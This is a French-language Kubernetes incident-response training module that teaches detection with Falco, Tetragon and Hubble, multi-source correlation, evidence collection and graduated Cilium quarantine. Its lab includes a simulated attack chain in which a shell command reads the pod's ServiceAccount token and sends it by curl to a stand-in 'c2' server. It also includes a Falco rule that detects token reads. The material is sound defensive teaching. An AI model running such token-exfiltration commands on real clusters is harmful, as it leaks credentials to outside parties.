# Module 6 — Détection, investigation et réponse à incident

> [← Module 5](06-module-5-cilium-securite.md) · [Index](README.md) · [Module 7 →](08-module-7-performance-production.md)

## 📖 Leçon du jour

Tu sais désormais voir (Falco, Tetragon, Hubble). Ce module t'apprend à **exploiter** ces signaux quand ça compte : qualifier une alerte, reconstituer une chaîne d'attaque, collecter des preuves avant qu'elles ne s'évaporent, confiner un pod sans le détruire et rédiger un rapport UTC défendable devant un auditeur DORA/NIS2. Le message central : aucun produit ne détecte tout seul ; la valeur naît de la **corrélation multi-signaux**, des tests négatifs et d'une réponse graduée.

**Durée** : 5 h · **TP associé** : TP 6 (chaîne d'attaque simulée dans `kind`, détection croisée, confinement, rapport). **Prérequis** : modules 3, 4 et 5 (Falco, `TracingPolicy`, Cilium/Hubble), `kind`, `helm`, `kubectl`, `cilium`, `jq`, 6 Go de RAM, 1 nœud kind, images `nicolaka/netshoot` et `nginx:alpine`, noyau ≥ 5.8 avec BTF.

**Le vocabulaire à ne pas confondre**

| Terme | Définition | Piège |
|---|---|---|
| **MITRE ATT&CK** | base de tactiques et techniques d'attaquants, dont une matrice conteneurs | une technique n'est pas une règle : plusieurs signaux ou aucun |
| **TTP / IoC / IoA** | mode opératoire / artefact (hash, IP, nom) / comportement suspect | l'IoC se périme vite ; l'IoA bien choisi survit au changement d'outil |
| **Triage** | qualification rapide : vrai/faux positif, gravité, périmètre, action | confondre « alerte reçue » et « incident confirmé » |
| **Chaîne de preuve** | artefacts horodatés, hashés et traçables, du prélèvement à la restitution | un journal copié sans source, heure UTC ni hash est contestable |
| **Confinement / kill switch** | isolement réseau, révocation d'identité, gel du workload / arrêt d'urgence testé | supprimer le pod détruit la preuve et peut déclencher une recréation |
| **Runbook** | procédure versionnée : rôles, étapes, critères de sortie, rollback | non rejoué en exercice, il ne résiste pas à 3 h du matin |

## 🏠 L'analogie du prof : l'enquête sur une scène de crime jetable

Un pod est une **scène de crime jetable** : dès qu'on le supprime, la pièce est démolie. Falco est le témoin qui raconte les gestes (processus, fichiers, ligne de commande), Tetragon le technicien qui pose des capteurs précis sur les hooks du noyau, Hubble le gardien des portes qui note qui entre et sort, l'audit Kubernetes le registre des appels à l'accueil. L'enquêteur photographie la scène, note l'heure UTC de chaque geste, vérifie qui confirme quoi, puis **ferme les portes sans brûler la pièce** : c'est le confinement gradué. Un rapport sans heure UTC, sans source ni hash reste un récit, pas une preuve.

**Enjeu hedge fund.** Un incident peut toucher un moteur de marché, une clé courtier ou des données clients. La réponse doit être rapide, graduée et prouvable : pas de suppression prématurée de preuves, pas de coupure de la salle sans décision humaine, pas de rapport sans UTC. DORA/NIS2 exige les traces de la détection, de la décision et du confinement.

## 6.1 MITRE ATT&CK pour conteneurs : la carte des tactiques

MITRE ATT&CK recense les tactiques et techniques des attaquants, avec une matrice dédiée aux conteneurs. Sers-t'en comme d'une **carte de couverture**, pas comme d'un catalogue de règles : une technique n'est pas une règle, elle peut produire plusieurs signaux ou aucun.

| Tactique | Techniques typiques | Signaux eBPF / Kubernetes |
|---|---|---|
| Initial access | image piégée, service exposé, exec non autorisé | pod suspect, audit K8s, exec conteneur |
| Execution | shell, script, binaire téléchargé | `execve`, parent inhabituel, arguments |
| Persistence | cron, sidecar, webhook, token | changements de specs, nouveaux workloads |
| Privilege escalation | pod privilégié, `hostPath`, capacités | `matchCapabilities`, montage hôte, `CAP_SYS_ADMIN` |
| Defense evasion | suppression de logs, `unshare`, `ptrace`, démontage | accès logs, namespaces, signaux, `mount` |
| Credential access | secrets, `/etc/shadow`, variables d'environnement | lecture de fichiers sensibles, `openat` |
| Discovery | scan réseau, DNS, API | rafales de connexions/DNS, `tcp_connect`, Hubble |
| Lateral movement | jeton, Service, pod voisin | nouvelle identité réseau, connexions internes |
| Collection / exfil | copie, envoi HTTP/DNS | volume sortant, destination inconnue |
| Impact | crypto-minage, saturation, destruction | processus gourmand, outil minier, effacement |

Les tactiques se recoupent : un vol de jeton de ServiceAccount relève autant de la credential access que du mouvement latéral. Ta matrice doit indiquer, pour chaque technique, **la source qui la couvre, la règle qui alerte, le test négatif et l'angle mort**. Une technique non couverte est une hypothèse de chasse, pas une case cochée.

> 💡 **Idée clé — IoC vs IoA** : l'IoC est un artefact (hash, IP, nom de domaine ou de binaire) qui change dès que l'attaquant recycle son outil. L'IoA décrit un comportement (lecture du jeton SA, exec suspect, sortie anormale) qui reste vrai si le binaire est renommé. L'IoA génère plus de faux positifs : ligne de base et exceptions étroites sont le prix à payer.

## 6.2 Scénarios et compositions de détection multi-signaux

Aucun capteur n'a la photo complète. Voici les cinq scénarios à connaître, avec leurs pièges.

- **Shell et reverse shell** : Falco (`Terminal shell in container`) et une politique `execve` Tetragon voient le shell ; le reverse shell ajoute une connexion sortante (Hubble) et souvent `curl`/`nc`. Piège : `kubectl exec` d'exploitation et maintenance déclenchent les mêmes signaux ; corrèle pod, parent, utilisateur et destination.
- **Crypto-minage** : CPU anormal, processus `xmrig` ou binaire non signé, connexion vers un pool, téléchargement. Piège : le binaire peut être renommé ; détecte aussi `/tmp`, le parent shell, le CPU et la destination.
- **Pod privilégié ou évasion** : Pod Security doit refuser les specs privilégiées ; en runtime, cherche `CAP_SYS_ADMIN`, `hostPath`, `nsenter`, montage de `/proc` ou de `/` hôte. Piège : une politique limitée à `execve` rate un conteneur qui exploite un binaire existant.
- **Mouvement latéral** : jeton de ServiceAccount utilisé pour lister des secrets ou joindre des Services internes inattendus. Piège : le trafic est légitime en L3/L4 ; il faut l'identité, l'audit K8s et une ligne de base.
- **Exfiltration** : DNS ou HTTP ; Hubble L7/DNS aide, mais un tunnel chiffré exige des métriques de volume et une analyse de destination.

```mermaid
flowchart LR
    A["Reconnaissance<br/>nslookup c2.ir-lab.svc"] --> B["Accès aux identifiants<br/>openat jeton ServiceAccount"]
    B --> C["Exécution<br/>sys_execve /usr/bin/curl<br/>parent sh"]
    C --> D["Exfiltration<br/>attacker vers c2:80"]
    D --> E["Confinement<br/>CiliumNetworkPolicy egress vide"]
    F["Falco<br/>IR token read CRITICAL"] -.-> B
    G["Tetragon<br/>process_kprobe"] -.-> C
    H["Hubble<br/>ALLOWED attacker vers c2"] -.-> D
    I["Hubble<br/>DROPPED apres quarantaine"] -.-> E
```

📐 **[Schéma : chaîne d'attaque, signaux par source et confinement sans destruction](diagrams/chaine-attaque-detection.svg)**

> ⚠️ **Erreur de débutant** : chercher un « produit » unique qui détecte tout. Falco ne voit pas les verdicts réseau, Hubble ne voit pas les fichiers, Tetragon ne corrèle pas seul l'audit K8s. La valeur vient de la **corrélation** et des tests négatifs.

## 6.3 Corrélation multi-sources : une horloge, des clés, zéro double comptage

| Source | Force | Limite | Clés utiles |
|---|---|---|---|
| Falco | règles comportementales, fichiers, processus | transport/ring buffer, faux positifs, pas de blocage par défaut | temps, pod, conteneur, processus, cmdline |
| Tetragon | hooks précis, actions noyau, événements structurés | politiques à écrire, coût des hooks, portée | `exec_id`, pod, namespace, parent, fonction |
| Hubble / Cilium | flux, verdicts, DNS, L7 | pas de fichiers/processus, buffer fini | identité, IP, pod, verdict, heure |
| Audit K8s | appels API, exec, changements de specs | volume, activation/exclusion à cadrer | utilisateur, verbe, ressource, namespace |
| Métriques / logs app | contexte métier, requêtes | horloges, format, rétention | timestamp, trace id |

**Les clés de jointure** sont : namespace + pod UID, conteneur, PID hôte, `exec_id` Tetragon, IP à un instant donné et une **fenêtre UTC**. IP et noms se recyclent : note toujours le pod UID et l'heure. Synchronise les nœuds avec NTP/chrony, car quelques secondes de décalage cassent une corrélation.

```text
06:12:01Z  Falco      lecture token SA (openat)     pod=attacker  proc=cat
06:12:01Z  Tetragon   execve /usr/bin/curl          pod=attacker  parent=sh
06:12:02Z  Hubble     ALLOWED attacker -> c2:80     DNS c2.ir-lab.svc
06:12:05Z  Hubble     DROPPED attacker -> c2:80     policy=quarantine
06:12:05Z  Cilium     confinement appliqué          pod=attacker encore Running
```

Deux capteurs qui voient la même action ne font pas deux faits indépendants : c'est une **confirmation**, pas un second événement. Note aussi les **événements perdus** (compteurs de drops) : une chronologie incomplète doit l'écrire noir sur blanc. En cas de désaccord entre sources, privilégie la source la plus proche de l'action (Tetragon pour un exec, Hubble pour un refus) et compare les horodatages.

## 6.4 Preuves, chaîne de conservation, faux positifs et pièges

**Collecter avant de détruire.** Le conteneur est éphémère : supprimer un pod détruit la couche inscriptible, les processus et souvent les logs locaux ; une recréation efface l'état. Respecte l'ordre de volatilité : mémoire/processus, specs du pod, logs et événements, flux Hubble, audit K8s, images. Pour chaque artefact, consigne **source, commande, heure UTC, hash SHA-256 et accès restreint**. Masque jetons, mots de passe et données clients dans le rapport.

Les faux positifs viennent de `kubectl exec` d'exploitation, des sauvegardes, des sondes et des images de debug. Traite-les par exceptions **étroites** (binaire, namespace, image, parent), jamais par désactivation globale. Mesure leur taux : il détruit la confiance plus vite qu'un angle mort connu.

> ⚠️ **Pièges de l'investigation** :
> - Confondre alerte et incident confirmé : le triage décide, pas la notification.
> - Supprimer le pod « pour remédier » : preuve détruite, workload recréé, incident qui repart.
> - Compter deux fois la même action vue par Falco et Tetragon, et annoncer deux attaquants.
> - Copier un journal sans source, sans UTC ni hash, puis le présenter comme preuve.
> - Chercher uniquement des IoC (nom de binaire, IP) : il suffit d'un renommage ou d'un changement de pool.

## 6.5 Confinement gradué, kill switch, chronologie et runbooks

Le confinement est **gradué** : observe, isole le réseau, révoque l'identité, neutralise le processus, puis coupe le workload ou le nœud.

| Palier | Mise en œuvre | Preuve | Risque |
|---|---|---|---|
| Observation | `Post` / Falco seul | alertes horodatées | bruit, angle mort |
| Isolation réseau | quarantaine Cilium ciblant le pod | Hubble `DROPPED`, pod `Running` | flux légitimes coupés si sélecteur large |
| Révocation d'identité | supprimer/rotation du ServiceAccount, des jetons | appels API refusés | jetons déjà émis |
| Neutralisation | Tetragon `Sigkill` ciblé après capture | `SIGKILL`, code 137 | tue un processus légitime |
| Coupure workload/nœud | `cordon`, `drain`, arrêt du pod | état du nœud | perte de preuves |
| Kill switch global | politique cluster-wide, arrêt d'un namespace | décision, test de rollback | impact trading |

Tu ne tues pas un processus si préserver la preuve et couper le réseau suffisent ; tu ne laisses pas non plus une exfiltration continuer le temps de « tout collecter ». Un **kill switch** doit être testé, limité par label/namespace, avec double validation ou break-glass journalisé, désactivation immédiate et journal de décision. Non testé, ce n'est qu'une intention ; sans retour arrière, c'est un second incident.

La **chronologie UTC** porte sur chaque ligne : heure UTC (NTP), acteur, action, source et fichier de preuve. Le **runbook** versionné couvre triage, rôles (incident commander, scribe, communication, juridique), collecte, confinement, éradication, restauration et post-mortem, avec des seuils de décision connus d'avance et un rollback testé.

```mermaid
flowchart TD
    P["1. Preparation<br/>runbook versionne, kill switch teste, UTC/NTP"] --> D["2. Detection<br/>Falco + Tetragon + Hubble + audit K8s"]
    D --> T["3. Triage<br/>confiance, gravite, perimetre"]
    T --> Q{"Preuves collectees<br/>et hashees ?"}
    Q -- "non" --> C0["Collecte d'abord<br/>pod YAML, logs, flux, SHA-256"]
    C0 --> C
    Q -- "oui" --> C["4. Confinement gradue<br/>reseau, identite, processus"]
    C --> E["5. Eradication<br/>revocation, correctif, image saine"]
    E --> R["6. Restauration<br/>rollback teste, surveillance renforcee"]
    R --> L["7. Lecons apprises<br/>rapport UTC, ATT&CK, regles, faux positifs"]
    L --> P
```

Le **rapport** final contient : résumé, périmètre, chronologie UTC (heure, source, pod, action, preuve), tactiques ATT&CK, détections par source, faux positifs, confinement appliqué, hashes, angles morts et remédiation.

> 🏦 **En production / hedge fund** : un incident de trading se joue en minutes. Garde une politique de quarantaine prête, un canal hors bande et un journal de décisions horodaté. Teste l'isolation sur un pod de marché synthétique, conserve les preuves hashées à accès restreint et prépare le récit DORA/NIS2 à partir de la chronologie UTC.

> **À savoir expliquer** : pourquoi collecter avant de supprimer un pod ; comment corréler Falco, Tetragon et Hubble sans compter deux fois le même fait ; pourquoi un IoC se périme face à un IoA ; pourquoi un kill switch doit être gradué, testé et réversible.

## 6.6 TP 6 — Chaîne d'attaque simulée, détection croisée, confinement et rapport

**Objectif** : simuler un vol de jeton et une exfiltration, détecter avec Falco, Tetragon et Hubble, collecter, confiner sans détruire et rapporter en UTC. **Cadre lab uniquement** (`kind`, cluster jetable).

### Étape 1 — Cluster, Cilium/Hubble, Tetragon et Falco

```bash
cat > /tmp/ir-kind.yaml <<'YAML'
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
networking:
  disableDefaultCNI: true
  kubeProxyMode: "none"
  podSubnet: "10.244.0.0/16"
nodes:
  - role: control-plane
YAML
kind create cluster --name lab-ir --config /tmp/ir-kind.yaml
helm repo add cilium https://helm.cilium.io/
helm repo add tetragon https://helm.cilium.io/
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm repo update
helm install cilium cilium/cilium -n kube-system \
  --set kubeProxyReplacement=true --set k8sServiceHost=lab-ir-control-plane \
  --set k8sServicePort=6443 --set ipam.mode=kubernetes \
  --set hubble.enabled=true --set hubble.relay.enabled=true
helm install tetragon tetragon/tetragon -n kube-system
cilium status --wait
kubectl -n kube-system rollout status ds/tetragon --timeout=180s
```

```bash
cat > /tmp/ir-falco-values.yaml <<'YAML'
driver:
  kind: modern_ebpf
falco:
  json_output: true
customRules:
  ir-rules.yaml: |-
    - rule: IR Read ServiceAccount Token
      condition: >
        evt.type in (open, openat, openat2) and evt.is_open_read=true
        and fd.name contains "/var/run/secrets/kubernetes.io/serviceaccount/token"
        and container
      output: "IR token read (pod=%k8s.pod.name proc=%proc.name container=%container.name)"
      priority: CRITICAL
YAML
helm install falco falcosecurity/falco -n falco --create-namespace -f /tmp/ir-falco-values.yaml
kubectl -n falco rollout status ds/falco --timeout=180s
```

Attendu : `cilium status --wait` sain, pods Tetragon et Falco `Running`. `fd.name contains ...` cible le jeton, `container` exclut l'hôte. Vérifie le chargement de la règle (`grep -i ir-rules` dans les logs Falco) : les champs dépendent de la version.

### Étape 2 — Cible, attaquant et collecte de référence

```bash
kubectl create namespace ir-lab
kubectl -n ir-lab create sa attacker-sa
kubectl -n ir-lab run c2 --image=nginx:alpine --labels app=c2 --port=80
kubectl -n ir-lab expose pod c2 --name=c2 --port=80 --target-port=80
kubectl -n ir-lab run attacker --image=nicolaka/netshoot --labels app=attacker \
  --overrides='{"spec":{"serviceAccountName":"attacker-sa"}}' --command -- sleep 3600
kubectl -n ir-lab wait --for=condition=Ready pod/attacker pod/c2 --timeout=120s
kubectl -n ir-lab apply -f - <<'YAML'
apiVersion: cilium.io/v1alpha1
kind: TracingPolicyNamespaced
metadata:
  name: ir-curl-exec
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Postfix"
              values: ["/curl"]
          matchActions:
            - action: Post
YAML
```

`c2` sert de serveur de collecte (journal nginx) ; `attacker` porte un ServiceAccount dédié et un jeton monté. La `TracingPolicyNamespaced` observe `curl` dans `ir-lab` sans bloquer et doit être en place **avant** l'attaque. Si `attacker` ne démarre pas, adapte la commande à l'entrypoint.

### Étape 3 — Simuler la chaîne d'attaque

```bash
kubectl -n ir-lab exec attacker -- sh -c '
  nslookup c2.ir-lab.svc.cluster.local
  TOKEN=$(head -c 24 /var/run/secrets/kubernetes.io/serviceaccount/token)
  curl -s -o /dev/null "http://c2/leak?d=$TOKEN"
  echo exfil_code=$?'
kubectl -n ir-lab logs c2 --tail=5
```

Attendu : `nslookup` résout `c2`, `exfil_code=0`, nginx logue `GET /leak?d=...`. La chaîne couvre découverte, identifiants, C2, exfiltration. Seuls 24 caractères du jeton partent : ne publie jamais ce jeton, note « tronqué » et son hash.

### Étape 4 — Détection croisée et collecte

```bash
kubectl -n falco logs ds/falco -c falco --tail=200 | grep 'IR token read'
kubectl -n kube-system logs ds/tetragon -c export-stdout --tail=300 | grep -i 'curl\|attacker'
cilium hubble port-forward &
hubble observe --namespace ir-lab --last 100
```

Attendu : Falco émet `IR token read` (CRITICAL) ; Tetragon montre `process_kprobe` pour `sys_execve` avec `/usr/bin/curl`, le pod `attacker` et le parent `sh` ; Hubble montre `attacker -> c2:80` en `ALLOWED`. **Test négatif** : `kubectl -n ir-lab exec attacker -- sleep 1` ne produit aucun événement Tetragon. Note l'heure UTC de l'attaque et de la lecture.

```bash
mkdir -p /tmp/ir-evidence
date -u +%Y-%m-%dT%H:%M:%SZ > /tmp/ir-evidence/collecte_utc.txt
kubectl -n ir-lab get pod attacker -o yaml > /tmp/ir-evidence/attacker-pod.yaml
kubectl -n ir-lab logs c2 > /tmp/ir-evidence/c2-nginx.log
kubectl -n falco logs ds/falco -c falco > /tmp/ir-evidence/falco.log
kubectl -n kube-system logs ds/tetragon -c export-stdout > /tmp/ir-evidence/tetragon.log
hubble observe --namespace ir-lab -o json --last 200 > /tmp/ir-evidence/hubble.json
sha256sum /tmp/ir-evidence/* > /tmp/ir-evidence/SHA256SUMS
```

### Étape 5 — Confiner sans détruire

```bash
kubectl -n ir-lab apply -f - <<'YAML'
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: quarantine-attacker
spec:
  endpointSelector:
    matchLabels:
      app: attacker
  ingress: []
  egress: []
YAML
kubectl -n ir-lab exec attacker -- curl -s -m 3 http://c2/ || echo "egress_bloque=$?"
kubectl -n ir-lab get pod attacker -o wide
hubble observe --namespace ir-lab --verdict DROPPED --last 30
```

`ingress: []` et `egress: []` activent le deny par défaut : `curl` échoue, Hubble montre `DROPPED` `attacker -> c2`, et le pod `attacker` reste `Running` avec fichiers et mémoire préservés. **Confinement sans destruction.** Extension : `kubectl -n ir-lab delete sa attacker-sa` après capture révoque l'identité sans supprimer le pod. Un sélecteur large couperait des flux légitimes : vérifie la cible et garde `kubectl delete cnp quarantine-attacker` comme retrait.

### Étape 6 — Rapport, critères de réussite et nettoyage

Rédige `/tmp/ir-evidence/rapport.md` : résumé, périmètre, chronologie UTC (heure, source, pod, action, preuve), ATT&CK, détections par source, faux positifs, confinement, hashes, angles morts, remédiation. Ajoute un tableau avec une ligne Falco, une ligne Tetragon (`execve /usr/bin/curl`) et une ligne Hubble (`ALLOWED` puis `DROPPED`), puis :

```bash
date -u +%Y-%m-%dT%H:%M:%SZ >> /tmp/ir-evidence/rapport.md
sha256sum /tmp/ir-evidence/rapport.md >> /tmp/ir-evidence/SHA256SUMS
```

**Critères de réussite** : trois sources installées et corrélées avec pod et heure UTC ; preuves hashées ; confinement appliqué, `curl` refusé, preuve Hubble `DROPPED` ; pod toujours `Running` ; rapport UTC/ATT&CK/remédiation ; aucun jeton en clair.

```bash
kubectl delete namespace ir-lab --ignore-not-found
helm uninstall falco -n falco
helm uninstall tetragon -n kube-system
helm uninstall cilium -n kube-system
hubble observe --help >/dev/null 2>&1 || true
kill %1 2>/dev/null || true
kind delete cluster --name lab-ir
rm -f /tmp/ir-kind.yaml /tmp/ir-falco-values.yaml
```

Archive rapport et preuves selon la rétention, puis supprime le cluster. Vérifie qu'aucun port-forward ne reste et que le namespace `falco` disparaît.

## 🧠 Vérifie ta compréhension

1. Pourquoi faut-il collecter les preuves avant de supprimer un pod, et quels artefacts sont les plus volatils ?
2. Comment corréler Falco, Tetragon et Hubble sans compter deux fois le même fait, et quelles clés utilises-tu ?
3. Quelle différence entre IoC et IoA, et pourquoi privilégier un IoA face à un attaquant qui change d'outil ?
4. Donne deux pièges d'un kill switch et les contrôles qui les réduisent.
5. Que doit contenir une chronologie d'incident exploitable par un audit ou un régulateur ?
6. Un conteneur lance un binaire minier renommé : quels signaux multi-source et quels tests négatifs prévois-tu ?
7. Pourquoi `egress: []` dans la NetworkPolicy de quarantaine bloque-t-il le trafic, et pourquoi ne pas supprimer le pod ?

<details><summary>Voir la réponse</summary>

1. Un pod supprimé emporte sa couche inscriptible, ses processus et souvent ses journaux ; une recréation efface l'état. Les plus volatils sont la mémoire et les processus (état runtime), puis les specs du pod, les logs et événements, les flux Hubble et l'audit K8s. Chaque prélèvement est horodaté UTC, sourcé, hashé en SHA-256 et à accès restreint.

</details>

<details><summary>Voir la réponse</summary>

2. En notant pour chaque fait sa source, le pod UID, le conteneur, le PID hôte ou l'`exec_id` et une fenêtre UTC ; une action vue par deux capteurs est une confirmation, pas deux événements. On synchronise les horloges par NTP/chrony et on documente les événements perdus. En cas de désaccord, on privilégie la source la plus proche de l'action.

</details>

<details><summary>Voir la réponse</summary>

3. L'IoC est un artefact (hash, IP, nom) qui change dès que l'attaquant recycle son outil ; l'IoA décrit un comportement (lecture de jeton SA, exec suspect, sortie anormale) qui reste vrai si le binaire est renommé. L'IoA a plus de faux positifs : il exige une ligne de base et des exceptions étroites, mais il survit au changement d'outil.

</details>

<details><summary>Voir la réponse</summary>

4. Un kill switch trop large peut couper un namespace ou un moteur de trading ; non testé, il échoue au mauvais moment ou bloque le rollback ; il peut aussi détruire des preuves. Contrôles : portée limitée par label/namespace, double validation ou break-glass journalisé, tests canari, désactivation immédiate et journal de décision horodaté.

</details>

<details><summary>Voir la réponse</summary>

5. Une suite horodatée UTC (NTP) indiquant pour chaque ligne la source, l'acteur, l'action, le pod ou la ressource, le niveau de confiance et le fichier de preuve avec son hash ; la décision et l'heure de chaque confinement ; les événements perdus, les écarts horlogers, les accès et la rétention. Sans source ni UTC, le rapport n'est pas défendable.

</details>

<details><summary>Voir la réponse</summary>

6. Falco peut alerter sur l'exec du binaire ou une lecture sensible, Tetragon sur `sys_execve` avec le parent et les arguments, Hubble sur la connexion sortante vers le pool et l'audit K8s sur les changements de specs. Comme le nom est trompeur, on s'appuie sur `/tmp`, le parent shell, la consommation CPU et la destination. Tests négatifs : un `sleep 1` via `exec` ne doit rien produire côté Tetragon ; un binaire légitime de debug ne doit pas déclencher la règle.

</details>

<details><summary>Voir la réponse</summary>

7. Dans une `CiliumNetworkPolicy`, des listes `ingress: []` et `egress: []` sans règle d'autorisation activent le deny par défaut pour les endpoints sélectionnés : le `curl` vers `c2` échoue et Hubble l'affiche en `DROPPED`. On ne supprime pas le pod parce que cela détruirait la couche inscriptible, les processus et les preuves, et le contrôleur pourrait le recréer ; la quarantaine laisse le pod `Running` pour permettre la collecte et une révocation d'identité propre.

</details>

## ✅ Synthèse

- MITRE ATT&CK conteneurs sert de **carte de couverture** : pour chaque technique, note la source, la règle, le test négatif et l'angle mort ; une technique non couverte reste une hypothèse de chasse.
- La détection fiable est **multi-signaux** : Falco pour processus/fichiers, Tetragon pour les hooks noyau, Hubble pour les flux, l'audit K8s pour les appels API ; aucun produit ne suffit seul.
- Corrèle avec namespace + pod UID, conteneur, PID/`exec_id`, IP à un instant donné et fenêtre UTC ; deux capteurs qui voient la même action donnent une confirmation, pas deux faits.
- L'IoC (hash, IP, nom) se périme vite ; l'IoA (comportement) résiste au renommage des outils, au prix d'une ligne de base et d'exceptions étroites.
- **Collecte avant de détruire** : mémoire/processus, specs, logs, flux, audit, images ; source, commande, heure UTC, SHA-256, accès restreint, jetons masqués.
- Le confinement est **gradué** : observation, quarantaine réseau Cilium, révocation d'identité, `Sigkill` ciblé, coupure du workload, kill switch global testé et réversible.
- Une quarantaine `ingress: []`/`egress: []` laisse le pod `Running`, bloque le trafic et produit une preuve Hubble `DROPPED` : c'est le réflexe du TP 6.
- Un kill switch doit être testé, limité par label/namespace, avec double validation ou break-glass journalisé, désactivation immédiate et journal de décision.
- Le rapport d'incident est un livrable réglementaire : chronologie UTC, ATT&CK, détections par source, faux positifs, confinement, hashes, angles morts, remédiation, sans aucun secret en clair.
- Les faux positifs (`kubectl exec`, sauvegardes, sondes, images de debug) se traitent par exceptions étroites et se mesurent ; leur taux détruit la confiance plus sûrement qu'un angle mort documenté.

> **À retenir** : la réponse à incident n'est pas une course à la suppression, c'est une **enquête horodatée en UTC**. Tu figes les preuves, tu corrèles les sources, tu fermes les portes sans brûler la pièce, et tu écris ce que tu as fait, pourquoi, et avec quel hash.

> [← Module 5](06-module-5-cilium-securite.md) · [Index](README.md) · [Module 7 →](08-module-7-performance-production.md)
